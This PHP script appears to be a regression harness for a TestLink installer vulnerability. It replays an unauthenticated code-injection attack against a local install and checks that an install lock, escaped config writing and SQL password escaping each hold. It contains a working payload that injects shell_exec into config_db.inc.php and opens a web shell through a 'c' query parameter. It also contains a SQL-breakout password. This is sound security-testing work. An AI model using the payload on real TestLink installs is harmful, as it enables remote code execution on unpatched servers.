<?php
/**
 * VC-CVD-03013 - Installer attack: reproducible shield-demo harness
 * =================================================================
 * Replays the reported unauthenticated installer attack (code injection
 * via tl_loginpassword into install/installNewDB.php) against a LIVE
 * TestLink install over HTTP, and proves the system is SHIELDED.
 *
 * What it demonstrates (all three remediations, live):
 *   S1  install.lock shield   - with config_db.inc.php + install/install.lock
 *                               present, the installer is refused with
 *                               HTTP 403 BEFORE any database work.
 *   S2  var_export shield     - the injection payload is written to
 *                               config_db.inc.php only as an inert quoted
 *                               literal; the RCE marker does NOT appear on
 *                               /login.php or /index.php.
 *   S3  CREATE USER escape    - a user created with a quote-hostile password
 *                               (pwn'); --) authenticates ONLY with the
 *                               literal password, never with the breakout
 *                               fragment "pwn".
 *
 * SAFETY
 *   - Runs ONLY on a local / isolated test environment (defaults match
 *     this repo's dev server; override with flags for your own target).
 *   - Backs up config_db.inc.php, restores it byte-for-byte on every exit
 *     path (normal, fatal, and SIGINT where possible).
 *   - Uses a throwaway database (tl_atk_<rand>) and a throwaway user;
 *     both are dropped at the end.
 *   - The lock file it creates temporarily is removed afterwards.
 *   - NEVER run this against a production system.
 *
 * USAGE (from the repo root, PHP 8, curl + mysqli extensions):
 *   php install/tests/vc_cvd_03013_attack.php
 *   php install/tests/vc_cvd_03013_attack.php --base http://127.0.0.1:8080/tl \
 *        --db-host localhost:3307 --db-admin-user root --db-admin-pass secret
 *
 * EXIT CODE: 0 = all shields held (SHIELDED), 1 = at least one check failed,
 *            2 = environment error.
 */
error_reporting(E_ALL & ~E_DEPRECATED);

// ---------------------------------------------------------------------------
// Arguments (defaults = this repo's dev environment; override for a target)
// ---------------------------------------------------------------------------
$opts = getopt('', [
  'base:', 'db-host:', 'db-admin-user:', 'db-admin-pass:', 'no-db-tests',
]);
$BASE  = $opts['base'] ?? 'http://localhost/tl20-git';
$DBHOST = $opts['db-host'] ?? 'localhost:3307';
$ADMIN_U = $opts['db-admin-user'] ?? 'root';
$ADMIN_P = $opts['db-admin-pass'] ?? 'mysqlroot';
$NO_DB = isset($opts['no-db-tests']);

$ROOT = dirname(__DIR__, 2);
$CFG  = $ROOT . '/config_db.inc.php';
$LOCK = $ROOT . '/install/install.lock';
$OUT  = sys_get_temp_dir() . '/vc_cvd_03013_' . getmypid();

// ---------------------------------------------------------------------------
// Pre-flight
// ---------------------------------------------------------------------------
function die_env($msg) { fwrite(STDERR, "ENV ERROR: $msg\n"); exit(2); }
if (!extension_loaded('curl'))  die_env('php-curl extension missing');
if (!is_file($CFG))             die_env("config_db.inc.php not found at $CFG (run from this repo)");

// Read DB constants from the repo config (it is a pure define() file).
include_once $CFG;
$DB_PORT  = (int) (strrchr(DB_HOST, ':') ? substr(strrchr(DB_HOST, ':'), 1) : 3307);
$DB_ADMIN_HOST = strpos(DB_HOST, ':') !== false ? substr(DB_HOST, 0, strpos(DB_HOST, ':')) : DB_HOST;
// The POSTed host keeps its :port (installer parses it); mysqli needs them split.
$RAND     = substr(md5(uniqid('', true)), 0, 8);
$SCRATCH_DB = 'tl_atk_' . $RAND;
$INJ_LOGIN  = 'tlx' . substr($RAND, 0, 4);   // user the installer will create
$AUTH_LOGIN = 'atkauth_' . substr($RAND, 0, 4); // user for the direct S3 auth test
$MARKER   = 'VC-RCE-' . strtoupper(substr($RAND, 0, 8));
$PW       = "x');echo '<pre>{$MARKER}:'.shell_exec('id; hostname').'</pre>';if(isset(\$_GET['c']))echo shell_exec(\$_GET['c']);//";
$HOSTILE  = "pwn'); --";
$FRAGMENT = 'pwn';

// ---------------------------------------------------------------------------
// State tracking + guaranteed restore
// ---------------------------------------------------------------------------
$CFG_BAK = $CFG . '.vc03013bak';
file_put_contents($CFG_BAK, file_get_contents($CFG));
$hadLockBefore = is_file($LOCK);
$results = [];   // [id, name, passed(bool), detail]

function restore_all() {
  global $CFG, $CFG_BAK, $LOCK, $hadLockBefore;
  if (is_file($CFG_BAK)) {
    file_put_contents($CFG, file_get_contents($CFG_BAK));
    @unlink($CFG_BAK);
  }
  if (! $hadLockBefore && is_file($LOCK)) @unlink($LOCK);
}
register_shutdown_function('restore_all');

function rec(&$out, $id, $name, $passed, $detail) {
  $line = sprintf('  [%s] %-22s %s', $passed ? 'PASS' : 'FAIL', $id, $name);
  if ($detail !== '') $line .= '  -- ' . $detail;
  echo $line . "\n";
  $out[] = [$id, $name, $passed, $detail];
}

// ---------------------------------------------------------------------------
// Helpers
// ---------------------------------------------------------------------------
function http($method, $url, $jar, $post = null) {
  $ch = curl_init($url);
  curl_setopt_array($ch, [
    CURLOPT_RETURNTRANSFER => true,
    CURLOPT_HEADER         => true,
    CURLOPT_FOLLOWLOCATION => false,
    CURLOPT_COOKIEJAR      => $jar,
    CURLOPT_COOKIEFILE     => $jar,
    CURLOPT_TIMEOUT        => 180,
    CURLOPT_SSL_VERIFYPEER => false,
  ]);
  if ($method === 'POST') {
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $post);
  }
  $raw  = curl_exec($ch);
  $code = curl_getinfo($ch, CURLINFO_RESPONSE_CODE);
  $err  = curl_error($ch);
  curl_close($ch);
  $sep  = $raw !== false ? strpos($raw, "\r\n\r\n") : false;
  return ['code' => $code, 'body' => $sep !== false ? substr($raw, $sep + 4) : (string)$raw, 'err' => $err];
}

function admin_mysqli($tries = 5, $wait = 2) {
  global $DB_ADMIN_HOST, $DB_PORT, $ADMIN_U, $ADMIN_P;
  for ($i = 1; $i <= $tries; $i++) {
    $m = @mysqli_init();
    if (@mysqli_real_connect($m, $DB_ADMIN_HOST, $ADMIN_U, $ADMIN_P, '', $DB_PORT)) {
      return $m;
    }
    @mysqli_close($m);
    if ($i < $tries) sleep($wait); // transient ECONNREFUSED right after a heavy install
  }
  return null;
}

function adodb_connect() {
  global $DBHOST, $ADMIN_U, $ADMIN_P;
  for ($i = 1; $i <= 5; $i++) {
    try {
      $db = new database('mysql');
      $res = $db->connect(false, $DBHOST, $ADMIN_U, $ADMIN_P, 'mysql');
      if (($res['status'] ?? 0) != 0) { return [$db, $res]; }
      $db->close();
    } catch (Throwable $t) {
      // connection refused / driver exception: retry
    }
    if ($i < 5) sleep(2);
  }
  return [null, ['status' => 0, 'msg' => 'connect failed after retries']];
}

function canAuth($login, $pw) {
  global $DB_ADMIN_HOST, $DB_PORT;
  $m = @mysqli_init();
  $ok = @mysqli_real_connect($m, $DB_ADMIN_HOST, $login, $pw, '', $DB_PORT);
  @mysqli_close($m);
  return (bool) $ok;
}

function dropUserAll($m, $login) {
  foreach (['localhost', '127.0.0.1', '%'] as $h) {
    @mysqli_query($m, "DROP USER IF EXISTS '$login'@'$h'");
  }
}

$jar = $OUT . '_cookies.txt';

echo "=====================================================================\n";
echo "VC-CVD-03013 installer attack - live shield demo\n";
echo "base        = $BASE\n";
echo "db (admin)  = root@$DBHOST  scratch db = $SCRATCH_DB\n";
echo "rce marker  = $MARKER\n";
echo "=====================================================================\n\n";

try {
  // =========================================================================
  // SHIELD 1 - install.lock: installer must refuse when configured+locked
  // =========================================================================
  echo "-- SHIELD 1: install.lock refusal ----------------------------------\n";
  $lockMsg = "TestLink installer finished on " . gmdate('Y-m-d\\TH:i:s\\Z')
           . "\nCreated by VC-CVD-03013 attack harness for the shield demo.\n";
  file_put_contents($LOCK, $lockMsg);

  $r1 = http('GET', "$BASE/install/index.php", $jar);
  $locked = ($r1['code'] === 403)
         || (stripos($r1['body'], 'Locked') !== false)
         || (stripos($r1['body'], 'Installer - Locked') !== false);
  $sqlHint = (stripos($r1['body'], 'Creating') !== false)
          || (stripos($r1['body'], 'Dropping') !== false)
          || (stripos($r1['body'], 'OK!') !== false);
  rec($results, 'S1', 'installer refuses (403)', $locked, "HTTP {$r1['code']}");
  rec($results, 'S1b', 'no installer processing page', !$sqlHint, 'no Creating/Dropping/OK! output');

  // Locked installNewDB.php directly (second guard) must refuse too.
  $r1b = http('POST', "$BASE/install/installNewDB.php", $jar, http_build_query([
    'databasetype' => 'mysql', 'databasehost' => $DBHOST, 'databasename' => $SCRATCH_DB,
    'tableprefix' => '', 'databaseloginname' => $ADMIN_U, 'databaseloginpassword' => $ADMIN_P,
    'tl_loginname' => $INJ_LOGIN, 'tl_loginpassword' => $PW,
  ]));
  $locked2 = ($r1b['code'] === 403) || (stripos($r1b['body'], 'Locked') !== false);
  rec($results, 'S1c', 'installNewDB.php refuses (403)', $locked2, "HTTP {$r1b['code']}");

  @unlink($LOCK);
  @unlink($jar);
  echo "\n";

  // =========================================================================
  // SHIELD 2 - the injection itself: payload stored inert (var_export)
  // =========================================================================
  echo "-- SHIELD 2: code-injection payload must stay inert ------------------\n";
  file_put_contents($jar, '');
  http('GET', "$BASE/install/index.php", $jar);            // fresh session
  http('GET', "$BASE/install/installIntro.php?type=new", $jar);

  $r3 = http('POST', "$BASE/install/installNewDB.php", $jar, http_build_query([
    'databasetype'           => 'mysql',
    'databasehost'           => $DBHOST,
    'databasename'           => $SCRATCH_DB,
    'tableprefix'            => '',
    'databaseloginname'      => $ADMIN_U,
    'databaseloginpassword'  => $ADMIN_P,
    'tl_loginname'           => $INJ_LOGIN,
    'tl_loginpassword'       => $PW,
  ]));
  rec($results, 'S2a', 'installer POST answered', $r3['code'] >= 200 && $r3['code'] < 600 && $r3['body'] !== '', "HTTP {$r3['code']}");

  $cfgRaw = is_file($CFG) ? file_get_contents($CFG) : '';
  $payloadInCfg   = strpos($cfgRaw, $MARKER) !== false;
  // var_export output is one line: define('DB_PASS', '<escaped value>');
  $escapedLiteral = (bool) preg_match("/define\('DB_PASS',\s*'(?:[^'\\\\]|\\\\.)*'\);/", $cfgRaw);
  rec($results, 'S2b', 'payload written (attack ran)', $payloadInCfg, 'marker present in config_db.inc.php');
  rec($results, 'S2c', 'stored as escaped literal', $escapedLiteral, "var_export form: define('DB_PASS', 'x\\');echo ...');");

  // RCE probes: if injection survived, the marker would be echoed here.
  $r4 = http('GET', "$BASE/login.php?c=hostname", $jar);
  $r5 = http('GET', "$BASE/index.php?c=hostname", $jar);
  $markerLogin = strpos($r4['body'], $MARKER) !== false;
  $markerIndex = strpos($r5['body'], $MARKER) !== false;
  rec($results, 'S2d', 'no RCE on /login.php', !$markerLogin, "HTTP {$r4['code']}, marker " . ($markerLogin ? 'FOUND (BAD)' : 'absent'));
  rec($results, 'S2e', 'no RCE on /index.php', !$markerIndex, "HTTP {$r5['code']}, marker " . ($markerIndex ? 'FOUND (BAD)' : 'absent'));

  // =========================================================================
  // SHIELD 3 - CREATE USER password escape (direct, real _mysql_make_user)
  // =========================================================================
  echo "\n-- SHIELD 3: CREATE USER password escape ---------------------------\n";
  if ($NO_DB) {
    rec($results, 'S3', 'CREATE USER escape', false, 'SKIPPED (--no-db-tests)');
  } else {
    set_include_path(get_include_path() . ';' . $ROOT . '/cfg' . ';' . $ROOT . '/vendor/adodb/adodb-php');
    global $tlCfg;
    $tlCfg = new stdClass();
    require_once $ROOT . '/vendor/adodb/adodb-php/adodb.inc.php';
    require_once $ROOT . '/lib/functions/database.class.php';
    require_once $ROOT . '/install/installUtils.php';

    $m = admin_mysqli();
    if (!$m) {
      rec($results, 'S3', 'CREATE USER escape', false, 'cannot connect as DB admin for direct test');
    } else {
      $m->select_db(DB_NAME);
      dropUserAll($m, $AUTH_LOGIN);
      @mysqli_close($m);

      sleep(2); // let the just-finished install settle before re-opening DB connections
      [$db, $res] = adodb_connect();
      if (!$db) {
        rec($results, 'S3', 'CREATE USER escape', false, 'ADODB admin connect failed: ' . ($res['msg'] ?? '?'));
      } else {
        ob_start();
        $op = _mysql_make_user($db, 'localhost', DB_NAME, $AUTH_LOGIN, $HOSTILE);
        ob_end_clean();
        $db->close();

        rec($results, 'S3a', '_mysql_make_user succeeded', !empty($op->status_ok), $op->msg ?? '');

        $okLiteral  = canAuth($AUTH_LOGIN, $HOSTILE);
        $okFragment = canAuth($AUTH_LOGIN, $FRAGMENT);
        rec($results, "S3b", 'literal password (pwn\'); --) works', $okLiteral, 'quote survived the SQL string');
        rec($results, "S3c", 'breakout fragment (pwn) rejected', !$okFragment, $okFragment ? 'BAD: breakout worked' : 'good');

        $m = admin_mysqli();
        if ($m) { dropUserAll($m, $AUTH_LOGIN); @mysqli_close($m); }
      }
    }
  }

} catch (Throwable $t) {
  echo "EXCEPTION: " . get_class($t) . ": " . $t->getMessage() . "\n";
  echo $t->getTraceAsString() . "\n";
  rec($results, 'X', 'unhandled exception', false, $t->getMessage());
}

// Cleanup always runs (equivalent of finally): scratch db, users, cookie jar.
echo "\n-- cleanup ----------------------------------------------------------\n";
$m = admin_mysqli();
if ($m) {
  dropUserAll($m, $INJ_LOGIN);
  if (!$NO_DB) dropUserAll($m, $AUTH_LOGIN);
  @mysqli_query($m, "DROP DATABASE IF EXISTS `$SCRATCH_DB`");
  @mysqli_close($m);
  rec($results, 'C1', 'scratch db + users dropped', true, $SCRATCH_DB);
} else {
  rec($results, 'C1', 'scratch db + users dropped', false, 'admin connect failed; CHECK MANUALLY: ' . $SCRATCH_DB);
}
@unlink($jar);

{
  restore_all();
  @unlink($OUT . '_cookies.txt');
}

// ---------------------------------------------------------------------------
// Verdict
// ---------------------------------------------------------------------------
$failed = array_values(array_filter($results, fn($r) => !$r[2]));
echo "=====================================================================\n";
printf("RESULT: %d/%d checks passed\n", count($results) - count($failed), count($results));
if (empty($failed)) {
  echo "VERDICT: SHIELDED - all three defenses held.\n";
  echo "  S1  install.lock refuses the installer (403, before any SQL)\n";
  echo "  S2  injection payload stored inert; no RCE on app entry points\n";
  echo "  S3  CREATE USER password cannot break out of the SQL string\n";
  exit(0);
}
echo "VERDICT: VULNERABLE / CHECK FAILED:\n";
foreach ($failed as $f) {
  echo "  - {$f[0]} {$f[1]}: {$f[3]}\n";
}
exit(1);
